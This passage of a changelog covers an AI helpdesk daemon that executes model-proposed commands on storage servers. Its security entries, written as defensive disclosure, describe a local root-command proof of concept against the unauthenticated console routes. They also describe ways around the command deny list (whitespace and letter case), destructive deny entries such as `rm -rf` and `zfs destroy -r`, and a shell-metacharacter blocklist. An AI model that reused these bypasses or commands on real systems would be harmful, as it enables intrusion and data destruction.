# Changelog

## v1.3.1 (2026-12-28) -- local Ollama models without a GPU

- **Thinking off for Ollama** (`"think": false`, on the OpenAI-compatible path `reasoning_effort: none`). Reasoning models such as
  Qwen 3.5 thought for minutes before the first visible word: over 60 s instead of 5 s for one sentence (i7-6700, no GPU). A model or
  server that refuses the field gets the request again without it.
- **Time limit for Ollama 600 s** (was 120/180 s): reading a prompt of 2200 tokens alone takes about one minute without a GPU.
- **Fix: `cs-aihelp ask` and every request without streaming failed with provider = ollama**, because `"stream": false` was missing
  and the streamed answer could not be parsed.
- **Built with Go 1.27.4** (before 1.27.2), CI and release use the same version.

## v1.3.0 (2026-12-02) -- SECURITY (part 2): /console/exec now wired up and sid-scoped; closes the "Not changed here" gap from v1.2.9

**Test-suite fix (same day, found while syncing `data/` for this release):**
`tests/ai_helpdesk_test.pl`'s "history roundtrip" section still called
`ai_new_conv_id()` / `ai_history_save()` / `ai_history_list()`, which no
longer exist in `aihelplib.pl` -- conversation-id minting, saving, and
listing moved to the Go daemon months ago (`go/history.go`, covered by
`go/history_test.go`); only `ai_history_load()` is still used Perl-side
(by `cs-aihelp.pl`'s `action=load`, the "Resume" button). The stale test
called an undefined subroutine and aborted the whole functional-test run
with exit 255 on every CI run. Fixed by rewriting that section to write a
`conv_<id>.json` fixture in the same format the Go daemon produces and
exercise `ai_history_load()` against it, instead of round-tripping through
the removed subs. `tests/run_tests.ps1`: 89 passed, 0 failed.

- **Follow-up to v1.2.9.** That entry flagged, under "Not changed here
  (flagged for a separate decision)", that `/console/exec` and
  `/console/ai-status` still looked up the live AI console session by
  **member name alone** -- so even after the auth_token fix, any process
  that could reach the (now-authenticated) daemon as the right member, or
  any other admin session for the same member, could still drive someone
  else's already-unlocked console. Investigating that gap also surfaced a
  second, independent bug: there was in fact **no live Perl caller of
  `/console/exec` at all** -- `cs-aihelp-exec.pl` always ran AI-proposed
  commands through the older, non-interactive `&socket()` channel
  regardless of `exec_access`, so `exec_access=console`'s documented
  "commands run in the live, already-unlocked shell" behavior did not
  actually happen (contradicting `cs-console.info`'s Finding 4.2, which
  claimed this wiring was already shipped end-to-end -- that doc is
  corrected separately).
- **Fix, Go daemon (`cs-aihelp-src/go`)**:
  - `console.go`: `handleConsoleExec` now requires a `sid` in its request
    body and resolves the session via a new `authorizedAIConsoleSession
    (member, sid)` helper -- it must be a live, gate-passed, non-closed
    `ai=true` session whose `member` matches the request AND whose `id`
    matches the given `sid`. Any mismatch (missing/unknown sid, wrong
    member, human System>Console session, ungated, or closed) returns the
    same generic error so as not to leak which part failed:
    `"no active console session for this browser -- unlock the console
    first (root/admin password)"`.
  - `handleConsoleAIStatus` no longer echoes the session's `sid` in its
    response -- that field used to let anyone who could call this route
    with just a member name learn the secret needed to drive the console;
    it now returns only `{ok, active}`.
  - The `sid` itself is unchanged in how it's produced/handed out: it is
    the same per-session id `cs-console.pl`'s `ai_open` action has always
    returned to the browser on a successful unlock (`{ok, sid, member}`) --
    that plumbing already existed, just wasn't being checked on `exec`.
  - Added `console_sid_test.go` covering the new gate directly: correct
    sid+member succeeds; missing sid, unknown sid, sid/member mismatch, a
    human (non-AI) session, an ungated session (`relay=false`), and a
    closed session are all rejected.
- **Fix, Perl frontend (`csweb-gui`)**:
  - `aihelplib.pl` (AI Helpdesk widget JS): captures the `sid` returned by
    `ai_open` into a new `_aiConsoleSid` variable and sends it as `sid` on
    every `/cgi-bin/cs-aihelp-exec.pl` exec call; clears it whenever the
    console is known to be gone (status check fails/errors); on a "no
    active console session" exec error, clears local state and
    transparently re-prompts for the password before retrying the same
    command, instead of leaving the user at a dead end.
  - `cs-aihelp-exec.pl`: now actually branches on `exec_access`. Under
    `exec_access=console` it calls the Go daemon's `/console/exec` with
    `{member, cmd, sid}` and passes its `{ok, output|error}` straight
    through; `exec_access=exec`/`ro` are unchanged and still use the
    existing `&socket()` channel. `ai_exec_allowed()` (deny/allow/mode
    gate) still runs first on every path, unchanged.
- **Also included (same day, separate kta1kri report): `exec_deny`
  whitespace-evasion fix, Go side.** `execDenyReason()` (console.go, the
  Go-side mirror of `ai_exec_validate()`'s `exec_deny` check) compared
  `cmd` and each deny entry only lowercased, never whitespace-normalized --
  a deny entry like `zfs destroy -r` (one space) did not match a proposed
  command containing `zfs destroy  -r` (two spaces, or a tab). Collapsed
  whitespace on both sides of the comparison (`strings.Fields` + `Join`)
  before matching; `aihelplib.pl`'s own copy of the same check was fixed
  the same day for consistency. The original command is unaffected and
  still runs as typed -- only the deny-list match is whitespace-
  insensitive now.
- **Not changed here**: `cs-console.info`'s Finding 4.2 still needs a
  correction pass to stop claiming this wiring predates this release.
- **Verification**: `go build ./...`, `go vet ./...`, `go test ./...` all
  clean; `perl -c` clean on both modified Perl files. Live lab test
  (open AI console, trigger an `[[ACTION]]`, confirm it now runs in the
  live PTY session and that a second tab without the sid is correctly
  re-prompted) still pending.

## v1.2.9 (2026-12-02) -- SECURITY: /console/* reachable without auth_token + exec_deny bypassed in console mode

- **Trigger**: Gea's local-lab security report (napp-it_cs 26.12.01.11,
  cs-aihelp 1.2.8, cs-console 0.5.9 linux-amd64): with an admin's AI
  Helpdesk console unlocked (`exec_access=console`, root password already
  entered), the daemon's `/console/ai-status`, `/console/exec`,
  `/console/poll` and `/console/input` routes accepted requests from ANY
  local process on the box -- a plain local account (uid 1001, no napp-it
  login) could run `curl` against `127.0.0.1:45555` directly and execute
  arbitrary commands as root in the admin's open console, bypassing
  `check_session()`, the admin-only check and `ai_exec_allowed()`/
  `exec_deny` entirely (those live in the Perl CGIs; a client that talks to
  the Go daemon directly skips them). PoC: `rm -rf` (listed in `exec_deny`)
  still ran, and `id > /root/..._proof.txt` confirmed uid=0. CVSS 4.0
  AV:L/AC:L/AT:P/PR:L/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N.
- **Root cause (`server.go`)**: `authConsole()` (and `auth()`) gate every
  route on `allowed_ip` (empty = loopback only, the default) + a Bearer
  `auth_token` -- but `auth_token` defaulted to **empty**, which is treated
  as "no token required" (`subtle.ConstantTimeCompare` is skipped entirely
  when `cfg.AuthToken == ""`). Any process able to reach the loopback port
  was therefore fully authenticated. Separately, `handleConsoleExec`
  (`console.go`) never consulted `cfg.ExecDeny` at all -- the Perl-side
  `ai_exec_validate()` deny-list check (case-insensitive substring match)
  is bypassed completely for commands that reach the console exec path
  directly.
- **Fix**:
  - `config.go`: `LoadConfig` now generates a random 256-bit `auth_token`
    (crypto/rand, hex) whenever one is missing -- both for a brand-new
    config and, as a one-time retrofit, for an existing config that still
    has `auth_token=` empty -- and persists it via the existing 0600
    `Save()`/`lockdownConfigFile()` path. Transparent to the Perl frontend:
    `aihelplib.pl`'s `ai_daemon_call()` already reads `auth_token` from
    this same config file on every call and sends it as `Bearer <token>`.
  - `console.go`: `handleConsoleExec` now runs the proposed command through
    a new `execDenyReason()` (mirrors `ai_exec_validate`'s case-insensitive
    substring match over `|`-separated `exec_deny` entries) before calling
    `execCommand()`, and refuses with the same kind of message Perl would
    give.
  - `console.go` (hardening): session ids are now a cryptographically
    random 128-bit value (`generateSessionID()`, `crypto/rand`) instead of
    `"c"+time.Now().UnixNano()` -- `/console/poll`, `/console/input` and
    `/console/stream` all trust `sid` alone (once past the IP+token gate)
    to pick one session, so the id itself should not be guessable.
  - **Not changed here (flagged for a separate decision)**: `/console/exec`
    and `/console/ai-status` look a session up by `member` name alone, with
    no per-session secret of their own (only `auth_token`, now mandatory,
    gates them) -- this is an intentional part of the existing design (the
    Helpdesk backend checks `ai-status` statelessly, not via the `sid` its
    own `/console/open` call got), but it does mean any caller holding the
    shared `auth_token` can drive any member's open AI console session.
    Tying `/console/exec` to a session-specific secret (e.g. one minted at
    `/console/open` and threaded back through the Perl CGI rather than
    looked up by `member`) would need a protocol change on the
    `cs-console.pl` side too and was left untouched pending Gea's review.
- **Changed files**: `go/config.go`, `go/console.go`, `go/main.go`
  (version), `VERSION`.
- Rebuilt with Go 1.27.2 (go.mod toolchain), `go vet` + `go test ./...`
  clean.

## v1.2.8 (2026-10-18, Go only) -- rebuilt with Go 1.27.2 (security fixes)

- Rebuilt with Go 1.27.2 (fixes in crypto/tls, net/http, net/textproto, html/template, os and the go command). No functional changes.

## v1.2.7 (2026-09-22, Go only) -- AI console commands never executed on Windows (ConPTY line-ending)

- **Trigger**: even after v1.2.6's `answerMaxTokens` fix was confirmed live
  (clean SSE stream, no truncation), Gea kept seeing "[" / near-empty
  answers for "zeige installierte Platten". The model's own visible text
  eventually revealed the actual problem: it had tried `Get-PhysicalDisk`,
  `Get-CimInstance`, `wmic diskdrive list brief` and `smartctl --scan` in
  successive turns and received NO output back from any of them, and once
  reported the command arriving mangled as `Get-Diskecho` -- i.e. the
  execution channel itself, not the answer-token budget, was still broken.
- **Root cause (console.go, `execCommand()`)**: the AI Helpdesk's
  `exec_access=console` mode types the model's proposed command as literal
  keystrokes into an already-open interactive console session (dialing the
  separate `cs-console` process, not spawning a new one), then writes a
  sentinel `echo <marker>` line and waits for it in the PTY output.
  `execCommand()` terminated both writes with a bare `"\n"`. On a Windows
  member this console is a real ConPTY (ConHost) session, where Enter is
  CR, not LF -- `data/howto.ai/cs-console.info` had already documented,
  for a *different* code path (`cs-console`'s own password-gate
  automation), that a bare `"\n"` is CONFIRMED to never submit a line on
  ConPTY; the input just sits in the shell's buffer. `console.go`'s
  daemon-side exec path was never ported to that fix. Consequence: the
  AI's command line never actually submitted, so the very next write (the
  `echo` sentinel) landed appended onto the same still-open input line --
  reproducing the exact `Get-Diskecho`-style mangling reported live -- and
  since neither line ever executed, no output ever came back, for every
  command variant tried, until `execCommand()`'s own timeout fired.
- **Fix**: `server.pl`'s `_get_tty` now includes the member's `platform`
  (already computed there via `_server_platform()`) in its JSON result;
  `cs-console.pl` forwards it as `platform` in the `/console/open` body
  (both the human System > Console path and the AI Helpdesk path);
  `console.go` stores it per session (`consoleSession.windows`) and adds a
  `lineEnding()` helper (`"\r\n"` for a Windows member, unchanged `"\n"`
  otherwise -- mirrors `cs-console.info`'s own platform split rather than
  switching unconditionally, so already-verified POSIX behavior is
  untouched). `execCommand()` now writes `cmd+lineEnding()` and
  `"echo "+marker+lineEnding()` instead of a bare `"\n"`.
- **Verification**: `gofmt -l` clean for the changed file, `go vet ./...`
  clean, `go test ./...` all pass. Perl syntax OK for `server.pl` and
  `cs-console.pl`. Live end-to-end console-exec verification (daemon
  redeployed, a real `[[ACTION]]` disk-listing command actually producing
  output) still pending as of this entry -- see `c:\opt\changelog.txt`
  for the live-test result once run.
- **Related**: `data/howto.ai/cs-console.info` (ConPTY line-ending
  finding, the precedent this fix follows), v1.2.6 below (the separate,
  already-fixed `answerMaxTokens` issue that was masking this one).

## v1.2.6 (2026-09-22, Go only) -- reasoning-model answers cut to near-nothing in normal chat (not just the status button)

- **Trigger** (Gea, live in the AI Helpdesk chat, reproduced twice): asking
  "zeige installierte Platten" came back as a single `[` character. The
  second live occurrence showed the model's OWN visible text explaining it
  was retrying with "einem vereinfachten, robusteren Befehl" because a
  prior attempt had produced no output -- i.e. the model itself was aware
  this kept happening.
- **Root cause (provider.go, `answerMaxTokens`)**: the same starvation
  pattern already fixed once for the status-button case (see the v1.2.x
  history below, cs_26.08.27) -- a reasoning-capable model (DeepSeek
  "v4-flash") spends part of its token budget on a hidden
  `reasoning_content` phase before writing the visible `content`/action
  block. `answerMaxTokens` was raised 1024->4096 back then, but 4096 is
  still not enough headroom once the request carries normal chat context
  (system prompt + RAG doc snippets + live_state + history), not just a
  status dump. DeepSeek's own API docs (api-docs.deepseek.com, checked
  2026-09-22) state a 64K-token DEFAULT `max_tokens` for their
  thinking-mode requests (128K with `reasoning_effort=max`), so our
  explicit 4096 was drastically below what the model expects to spend on
  reasoning alone -- it was clipping mid-"thought", before any/most of the
  visible answer.
- **Fix**: `answerMaxTokens` 4096 -> 32768. Kept below DeepSeek's own 64K
  default (headroom for the model, but avoids risking a hard rejection
  from the other providers that share this same constant -- OpenRouter
  free-tier routes, the generic openai-compatible slot2 endpoint -- which
  may cap max output tokens lower). Ollama's native streaming path
  (`ollamaNDJSONStream`) sends no `max_tokens` at all and is unaffected.
  If 32768 still proves insufficient for a given provider/model, raise
  further -- no technical ceiling beyond per-request timeout/cost.
- **Verification**: `go vet ./...` clean; `go test ./...` -- all existing
  tests (config_test.go, exec_test.go, history_test.go, lifecycle_test.go,
  provider_test.go, provider_stream_test.go, rag_test.go, ssrf_test.go)
  pass. NOT live-reproduced against the new build yet -- deploy was
  blocked in this session (see napp-it cs changelog.txt cs_rc_26.09.21.34
  for why) and needs Gea to finish it locally with admin rights.
- **Related, same session**: the AI Helpdesk chat UI's "Quellen: ..."
  sources listing was removed (napp-it cs side, aihelplib.pl, not this Go
  project) because it was showing unrelated web-research links (DuckDuckGo
  results for the ambiguous German word "Platten") -- unrelated to this
  fix, but reported/found in the same live session.

## v1.2.5 (2026-09-02, Go only) -- streaming chat requests had no HTTP timeout, could hang forever

- **Trigger** (Gea, live-test of AI Helpdesk / imageindex / Media
  Selection across localhost, .112, .189): a widget chat request via
  Provider2 ("Inhouse Provider", OpenAI-compatible, routed through
  cs-proxy's AI edge) hung indefinitely -- 2+ minutes, no response, no
  error, no new entry in any log, daemon alive with idle CPU (blocked
  on I/O, not computing).
- **Root cause (provider.go)**: `openaiSSEStream()` -- the streaming
  path `providerAnswer()` uses for widget chat (`emit != nil`) -- got
  its `*http.Client` from `httpClientForEndpoint()`, which built a
  plain `&http.Client{}` / `&http.Client{Transport: ...}` with no
  `Timeout` set at all. Unlike the non-streaming path in
  `callProvider()`, where `postJSON()` always sets `client.Timeout`
  (120s default), `http.Client.Do()` has no timeout of its own --
  so a stuck/unresponsive upstream (here: cs-proxy's AI edge) blocked
  the request forever. Because server.pl's request queue is serial
  per client, this could stall the whole AI Helpdesk for that session,
  not just the one question.
- **Fix**: `httpClientForEndpoint()` now sets `Timeout: 180 * time.Second`
  on every client it returns (180s, a bit above the existing 120s used
  elsewhere in this file, to leave headroom for slow first-token
  latency before streaming output starts). `ollamaNDJSONStream()`'s
  separate ad-hoc client (local/free-mode Ollama streaming) had the
  identical gap and got the same 180s ceiling for consistency.
- **Not fixed here** (documented as a known limitation, flagged for a
  future napp-it cs release): Media Selection's Windows symlink
  creation (`New-Item -ItemType SymbolicLink`) silently creates 0
  links without admin privileges / Developer Mode -- unrelated Perl-
  side finding from the same live-test session, tracked in the
  csweb-gui repo (`action.pl.clg`), not part of this Go module.

## v1.2.4 (2026-09-02, Go only) -- Inhouse Provider (private-LAN https): fix TLS cert rejection

- **Trigger** (Gea, live widget use against member .189's cs-proxy AI
  edge): "widget -> .189 proxy / Question: analyse pool on
  localhost~127.0.0.1 / Post
  \"https://192.168.2.189:8443/v1/chat/completions\": tls: failed to
  verify certificate: x509: certificate signed by unknown authority".
  "Inhouse Provider" endpoints point at our own cs-proxy AI edge
  (cs-proxy-src/ai.go) running on a member or the frontend itself,
  which always serves a self-signed certificate by design -- there is
  no CA to verify against. The daemon's outbound HTTPS calls used a
  plain `&http.Client{}` everywhere (confirmed via grep across
  provider.go/research.go/server.go -- no `tls.Config` /
  `InsecureSkipVerify` anywhere), so Go's default strict certificate
  validation rejected the connection outright. The Perl fallback path
  (`aihelplib.pl::ai_provider_call`) already handles exactly this case
  (retries insecurely on an SSL/verify/CA error); the Go daemon --
  which is what the widget actually talks to -- had no equivalent.
- **Fix (provider.go)**: new `httpClientForEndpoint(ep string,
  allowPrivate bool) *http.Client` -- returns a client with
  `InsecureSkipVerify: true` ONLY when the endpoint is `https://` AND
  its host is loopback/RFC1918-private (new `isPrivateOrLoopbackHost`/
  `hostOf` helpers in ssrf.go) AND the user has already opted in to
  private endpoints (`ssrf_allow_private=yes` -- auto-set at Save time
  for any private-LAN provider endpoint, see the Perl-side
  `cs_rc_26.09.02_07`/`_09` fixes in the csweb-gui repo). A
  public-internet endpoint (api.openai.com, openrouter.ai, ...) always
  keeps full certificate verification, regardless of that flag.
  Wired into the two live call sites for the openai-compatible chat
  path: `callProvider()`'s client (non-streaming) and
  `openaiSSEStream()` (the streaming path the widget actually uses,
  called from `providerAnswer()`). `freeOpenRouterStream()` now passes
  `allowPrivate=false` explicitly (public endpoint, must never relax).
  `ollamaNDJSONStream` (local http Ollama, never https/private in
  practice) left untouched.
- **Verified**: `go build ./...`, `go vet ./...` and `go test ./...`
  all pass (existing suite, plus `provider_stream_test.go`'s
  `openaiSSEStream` call updated for the new `allowPrivate` parameter).
  Live end-to-end check pending after deploy: repeat the widget
  question that triggered the original error against
  `https://192.168.2.189:8443/v1/chat/completions`.
- **Not changed / still open**: no code path relaxes verification for
  a *public* https endpoint under any config -- only loopback/private
  hosts, and only when the user already flagged them as intentionally
  private. cs-proxy's own cert generation/rotation is unchanged.
- **Files**: go/ssrf.go, go/provider.go, go/provider_stream_test.go.

## (2026-08-27, Perl only) -- AI Helpdesk: status short-command buttons + always-on member context

- **Trigger**: a multi-part request to (1) always pass member identity
  (`current{'on'}`) to the AI on every `/ask` call, and (2) replace the
  widget's "Provider" select and the full page's "AI Helpdesk --
  <member>" label with 6 small status buttons (Pool/Disk/OS/CS/Jobs/
  Member) that call server.pl's new "status xxx" short command (see
  changelog.txt / status.info -- that server.pl/status.pl work is not
  part of this repo) and feed the result back to the AI as "analyse
  data for <class>: ...".
- **cs-aihelp.pl**: new `action=status` endpoint -- session-gated,
  validates `class` against `pool|disk|os|cs|jobs|member`, calls
  `&socket("status <class>", $ip, 60)` and returns the raw output as
  JSON. Deliberately bypasses the `ai_exec_allowed()`/exec_access
  pipeline, same trust class as the existing fixed hi/on/mver short
  commands. Also: `live_state` now always includes `member on: ...`
  (from `&socket('on', $ip, 6)`), independent of `tool_use=yes`.
- **aihelplib.pl**: new shared `ai_status_buttons_html()` producing a
  compact 2-row x 3-column CSS grid of small buttons, and new JS
  `_aiStatusFetch(cls)` (in `ai_chat_js()`) that POSTs `action=status`
  and forwards the answer into the chat log via the normal ask flow.
  Widget (`ai_popup()`): Provider select removed, buttons placed in the
  same row as Abort/Resume/New; header text changed to "Click Ask AI to
  show/hide widget" (also added as the floating toggle button's title).
  Full page (`ai_chat_page()`): "AI Helpdesk -- <member>" label removed,
  buttons placed inline before "Mode:"; iterated per feedback ("toolbar
  einzeilig", "MIT & KLEINEN buttons links neben mode auswahl", finally
  "statuszeile einzeilig mit 2x3 kleinen buttons links neben mode
  auswahl") to a fixed small 2x3 grid with `flex-wrap:nowrap` on both
  toolbar rows so the status line stays a single line.
- **Tests**: `perl -c` both files, `ai_compile_check.pl`,
  `run_tests.ps1` -- 87/87 passed after sync.
- **Follow-up (same day)**: layout finalized to "statuszeile einzeilig
  mit 2x3 kleinen buttons links neben mode auswahl" (see above). Also,
  "Klick z.B. auf pool soll direkt ohne rueckfrage &ask('status pool')
  aufrufen und an ki als 'analyse pool on $current{'os'}' uebergeben
  werden" -- the button click already skipped any confirmation step
  (`_aiStatusFetch()` calls `_aiCall()` directly); what changed is the
  prompt text itself: `action=status` now also fetches `&socket('on',
  $ip, 6)`, parses its `os` field, and returns a ready-made
  `analyse <class> on <os>:\n<output>` prompt (`prompt` JSON field) so
  the AI gets the member's OS as context, not just a generic "analyse
  data for <class>" label. `_aiStatusFetch()` sends `d.prompt` as-is.
- **Follow-up 2 (same day)**: the AI was seen proposing its OWN
  diagnostic command plan and asking the user to confirm running it,
  instead of just analysing the injected status data -- because
  server.pl had not yet been restarted (see below), `status $class`
  itself was failing, and the AI was being asked to "analyse" an error
  string. Fixed in `cs-aihelp.pl`'s `action=status`: (1) short-circuits
  with `{ok:0,error:...}` when the underlying `status $class` call
  itself failed/errored, instead of forwarding the error to the AI;
  (2) `label` is now the short bubble text `"analyse <class> on
  <member>"` (uses `$member`, i.e. `$in{member}`, not the OS), separate
  from `prompt`, the full text actually sent to the AI, which now
  explicitly instructs it to "answer directly using ONLY this data --
  do not propose or ask to run any further commands". In `aihelplib.pl`,
  `_aiCall(log, question, toolResults)` gained two optional params,
  `dispQ` (shown in the "Q:" bubble instead of the full question/data)
  and `noPlan` (bypasses the toolbar's act/plan prefix for this one
  call so a status-button click is always answered directly, not held
  back as a plan-only proposal); `_aiStatusFetch()` passes `d.label` /
  `true` for these.
- **Follow-up 3 (same day)**: Gea: "im widget fehlt der mode 1/2
  selector" -- the widget's Provider select (`#aihelp_p_provider`,
  values mode1/mode2, read by `_aiAccessMode()`) had been removed
  entirely in favour of the status buttons; restored, now sitting in
  the same compact row as the buttons (select first, buttons after).
- **Separate live-only fix, not in this repo** (server.pl/socketlib.pl
  are not tracked here): after restarting server.pl, "status pool"
  via the napp-it console still failed ("status : The term 'status' is
  not recognized...", a raw PowerShell error). Root cause:
  `socketlib.pl`'s `&socket()` decides whether to base64-wrap
  (`b64cmd:`) a command based on a hardcoded whitelist regex of
  status-class prefixes (`hostname|hn|sc|rh|on|hi|os|dn|ip|fn|alive|
  stat|mem|mver|monitorupdate`) -- it has `stat`, not `status`, and
  `stat\b` does not match `status pool` (no word boundary between
  "stat" and "us"), so the command got base64-encoded and arrived at
  server.pl as `b64cmd:...`, one step before server.pl's own
  `if ($q =~ /^status\s+.../)` check (which runs before the `b64cmd:`
  decode). Fixed by adding `status` to the same whitelist regex in all
  3 places in `socketlib.pl`'s `&socket()`. See changelog.txt for the
  full writeup (this file lives outside the cs-aihelp-src repo).

## (2026-08-26, Perl only) — fullscreen helpdesk: exact JS-computed page height

- **Trigger**: "Help > AI Helpdesk sollte nach reload die ganze seite inkl
  toolbar zeigen mit scrollbar im antwort bereich" — after a page reload the
  toolbar (Provider/Mode/Actions selects + Ask/Abort/Resume/New) was below
  the fold and not visible without scrolling the whole browser page.
- **Root cause**: the container's height was a static CSS guess,
  `height:calc(100vh - 150px)`. The actual space used above the container
  (napp-it menu, breadcrumb, the "AI helpdesk for ..." status bar) varies
  by browser/zoom and was more than 150px in the reported case, so the flex
  box was taller than the remaining viewport — the page itself scrolled and
  the toolbar (the last flex child) ended up off-screen.
- **Fix**: dropped the static height guess. A small JS helper (`_aiFitPage`,
  inline in `ai_chat_page()`) measures the container's real
  `getBoundingClientRect().top` after render and sets an exact pixel height
  (`window.innerHeight - top - 8px`), on load and on window resize. The
  previously separate "Mode: ..." info paragraph (printed *after* the
  container, so its height wasn't part of the old calc at all) is now
  folded into the toolbar row itself, so the whole visible page is a single
  measured flex box: only the answer/log area scrolls internally
  (`#aihelp_log`, `overflow-y:auto`), the question box scrolls its own
  textarea, and the toolbar (`flex:0 0 auto`) is always fully visible at a
  fixed height at the bottom — the page itself never scrolls.
- **Testbase drift caught again**: while re-verifying the prior security-audit
  fix's test-suite edit after this change, `sync.ps1` overwrote
  `tests/ai_helpdesk_test.pl` back to the pre-fix version, because
  `sync.ps1` copies test files FROM `C:\opt\testbase\` INTO the repo, not
  the other way round — a repo-only test edit is silently reverted on the
  next sync. Re-applied the "find allowed" test fix to
  `C:\opt\testbase\ai_helpdesk_test.pl` (the actual source of truth), then
  re-synced. 87/87 tests pass.
- **Perl-only change** (`ai_chat_page()` in `aihelplib.pl`) — no Go/daemon
  change, no version bump.

## (2026-08-26, Perl only) — security audit: exec_access=exec metachar gap + case-sensitive exec_deny

- **Trigger**: "funktions und security audit cs-aihelp durchfuehren" — a full
  functional + security review of the exec/console/act code path
  (`ai_exec_validate()`/`ai_exec_allowed()` in `aihelplib.pl`,
  `cs-aihelp-exec.pl`, `server.pl`'s dispatcher, `ssrf.go`, `server.go`,
  auth/session/rate-limiting, history conv-ID sanitization). Two findings,
  both fixed the same day, user approved with "ja":
- **HIGH — exec_access=exec metachar blocklist too narrow**: the Perl-side
  guard only rejected `; & | \` newline $( <(`, while `server.pl`'s actual
  dispatcher shell-wraps on a wider set (`| & ; < > * ? $ ' " \` ( )`). A
  command containing `>` (redirection), `*`/`?` (wildcards), or quotes could
  pass Perl-side `exec_access=exec` validation yet still be routed to a real
  shell on the backend — e.g. enabling arbitrary file writes via output
  redirection. Fixed by broadening the Perl regex to match `server.pl`'s
  actual shell-routing detection: `/[;&|\`\n<>*?'"()]|\$/`. A command needing
  any of these shell features must now use `exec_access=console` instead.
- **MEDIUM — exec_deny case-sensitive**: the deny-list did a case-sensitive
  substring match, so e.g. `exec_deny=format` could be bypassed on Windows
  targets by typing `FORMAT` (Windows commands are case-insensitive).
  Fixed: `exec_deny` matching is now case-insensitive (`lc()` on both sides).
- **No other findings**: SSRF guard, auth (IP allowlist + constant-time
  Bearer token compare), per-IP rate limiting, `server.pl`'s per-command
  `IPC::Run` timeout coverage (all branches, confirmed already fixed
  2026-08-17, predates this session), and history conv-ID sanitization
  (`[^A-Za-z0-9_.-]` stripped both sides, no path traversal) were reviewed
  and found sound. `check_session()`/`load_group_auth()` authorize by
  session role (admin/operator), not per-member — consistent with napp-it
  cs's overall single-admin-team trust model, not treated as a gap.
- **Perl-only change** (`ai_exec_validate()` in `aihelplib.pl`) — no Go/
  daemon change, so no new release/version bump; usual live-deploy + git
  sync + test cycle. Updated `tests/ai_helpdesk_test.pl`'s "find allowed"
  test (the old test command used a quoted wildcard, now correctly
  rejected) and added a new test confirming the rejection. 87/87 tests
  pass.

## v1.2.2 (2026-08-26) — exec/console: never propose an interactive install

- **Root cause found**: `server.pl`'s general command dispatcher runs
  arbitrary AI-proposed commands via an UNTIMED backtick/cmd.exe path (no
  per-command timeout at all -- only `curl` gets a timed `IPC::Run`
  array-exec, per a documented earlier incident in
  `data/howto.ai/behaviours.info` Gotcha #15, where that same untimed
  path hung `server.pl`'s single serial request queue COMPLETELY and
  needed an admin-rights process-tree kill to recover). Question that
  surfaced this: "wenn ich sage, installiere smartmontools, klappt das
  falls interaktiv rueckfragen kommen?" -- answer: no, a command that
  blocks on a Y/n or license prompt hangs forever with nothing to answer
  it, and blocks every other request for that member, not just the one
  install.
- **Mitigation (prompt-side, both `execHintFor()` in `go/app.go` and the
  Perl mirror `ai_exec_hint()`)**: the model is now told explicitly that
  commands run with no interactive terminal and no timeout, and must
  NEVER propose an installer/package command without its
  non-interactive/silent flag (`apt-get install -y` +
  `DEBIAN_FRONTEND=noninteractive`, `winget install --silent
  --accept-package-agreements --accept-source-agreements`, `choco
  install -y`, `yum/dnf install -y`, `pkg install -y`, `msiexec /quiet`),
  should check first whether the thing is already installed/running
  before proposing an install, and should explain rather than propose
  when a command has no non-interactive form.
- **Correction (added later the same day)**: this entry originally
  claimed the dispatcher itself "still has no general per-command
  timeout for non-curl commands" and that a fix was out of scope. That
  was wrong -- `server.pl`'s command dispatcher (the `run cmd -> file`
  block, ~line 1600) was already generalized to wrap EVERY branch (curl
  array-exec, `powershell -encodedcommand` array-exec, shell-metachar
  commands, and the plain-command fallback) in `IPC::Run run(..., timeout
  ($timeout))` -- fixed 2026-08-17 ("audit H1"), before this release and
  before this investigation. `$timeout` defaults to 60s, well inside the
  AI Helpdesk's own 120s client-side wait, and `IPC::Run`'s `timeout()`
  kills the child on expiry rather than leaving it running. So a
  smartmontools-style install that blocks on a Y/n prompt already gets
  killed and returns an error after 60s -- it does NOT hang `server.pl`
  forever the way the `behaviours.info` Gotcha #15 incident (which
  predates the H1 fix) did. The prompt-side non-interactive-flags
  mitigation above is still worth keeping (a clean silent install beats
  a 60s timeout + error), but no dispatcher change is needed.
- **Full-screen layout fix (Perl/JS, shipped in the same tag)**: dropped
  the outer `aihelp_page` div's `min-height:520px`, which could force
  the whole page to scroll on short browser windows and push the
  napp-it menu bar out of view. Log and question now each scroll
  internally (own scrollbar) and shrink first when space is tight; the
  toolbar (`flex:0 0 auto`) never shrinks and stays fully visible at a
  fixed height. All three areas (answer, question, toolbar) are always
  visible now, regardless of window size.

## v1.2.1 (2026-08-26) — exec/console: act, don't just explain

- **Stronger exec-mode system-prompt instruction**: in `exec_access=exec`
  ("act") or `exec_access=console`, the model is now explicitly told it
  has *direct command execution available in this session* and must ACT
  (emit an `[[ACTION]]{"cmd":...}[[/ACTION]]` block) when the user asks
  it to DO or DETERMINE something, instead of writing prose instructions
  for the user to run themselves. It's also told what happens next: the
  command's output comes back to it as DATA on the next turn, and it
  should read/evaluate that output and either propose the next command
  or give the final answer -- not hand the raw output back to the user
  to interpret. Example that motivated this: "ist samba oder ksmbd
  installiert?" should now make the AI check itself (e.g. propose a
  package/service query) rather than telling the user how to check.
  Changed in both `go/app.go` (`execHintFor`, the actual code path live
  traffic uses via the Go daemon) and the Perl mirror in
  `data/menues/_lib/windows/aihelplib.pl` (`ai_exec_hint`, used by the
  Perl test suite). No change to exec_mode/exec_allow/exec_deny gating
  or the confirm-click requirement -- this only changes what the model
  is told to attempt, not what it's permitted to run.
- **Note**: unlike the prior Perl/JS-only entries below, this DOES touch
  `go/app.go`, so the running `cs-aihelp.exe` binary only picks it up
  after a new build + release + GUI download/update (the live daemon
  currently serving requests still has the old, weaker wording until
  then).

## (2026-08-26, Perl/JS/docs only -- no Go daemon change, no new binary release) — full-screen layout, act vs console docs

- **Full-screen AI Helpdesk layout**: the toolbar (Provider/Mode/Actions
  selects + Ask/Abort/Resume/New buttons) moved to the very bottom of the
  page, below the question textarea. Final top-to-bottom order: answer/log
  (top) -> question (middle) -> toolbar (bottom). Two Gea-driven layout
  iterations landed today: log moved above the question box first
  (`cs_26.08.26_17`), then the toolbar moved below the question box
  (`cs_26.08.26_18`). The floating popup widget (`ai_popup()`) is
  unaffected -- only the full-screen page (`ai_chat_page()`) changed.
- **Docs: precise "act" vs "console" exec semantics** clarified in
  `data/howto.ai/ai-helpdesk.info` (Security Model section), read by the
  Go daemon's RAG so the AI itself can now explain this correctly if
  asked: `exec_access=exec` ("act" mode, the GUI's "act (exec)" option)
  is an ALLOW-LIST -- a proposed command only runs if its class is
